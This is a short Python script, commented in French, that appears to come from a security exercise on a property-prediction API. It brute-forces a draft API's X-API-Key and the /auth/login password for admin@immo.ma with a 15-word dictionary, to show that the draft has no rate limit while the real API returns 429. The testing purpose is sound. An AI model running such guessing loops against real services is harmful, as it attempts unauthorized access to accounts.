"""Attaque 2 : deviner le secret par dictionnaire.

Brouillon : essais de clé X-API-Key sans aucune limite -> la clé "admin" tombe.
API réelle : essais de mot de passe sur /auth/login -> 401 puis 429 (10/min par IP).
"""
import requests

from cibles import API, BIEN, BROUILLON, CERT_CLIENT

DICO = ["123456", "password", "azerty", "secret", "root", "test", "immo", "maroc",
        "qwerty", "letmein", "admin123", "admin", "changeme", "motdepasse", "000000"]

print("== brouillon : dictionnaire de clés ==")
for i, cle in enumerate(DICO, 1):
    r = requests.post(BROUILLON + "/predict", json=BIEN, headers={"X-API-Key": cle})
    print("essai %2d cle=%-10s -> %s" % (i, cle, r.status_code))
    if r.status_code == 200:
        print("CLE TROUVEE :", cle, "en", i, "essais ->", r.json())
        break

print("== API réelle : dictionnaire de mots de passe sur /auth/login ==")
cible = "admin@immo.ma"
codes = []
for i, mdp in enumerate(DICO, 1):
    r = requests.post(API + "/auth/login", json={"email": cible, "mot_de_passe": mdp},
                      verify=CERT_CLIENT)
    codes.append(r.status_code)
    print("essai %2d mdp=%-10s -> %s %s" % (i, mdp, r.status_code, r.json().get("detail")))
print("bilan :", {c: codes.count(c) for c in sorted(set(codes))})
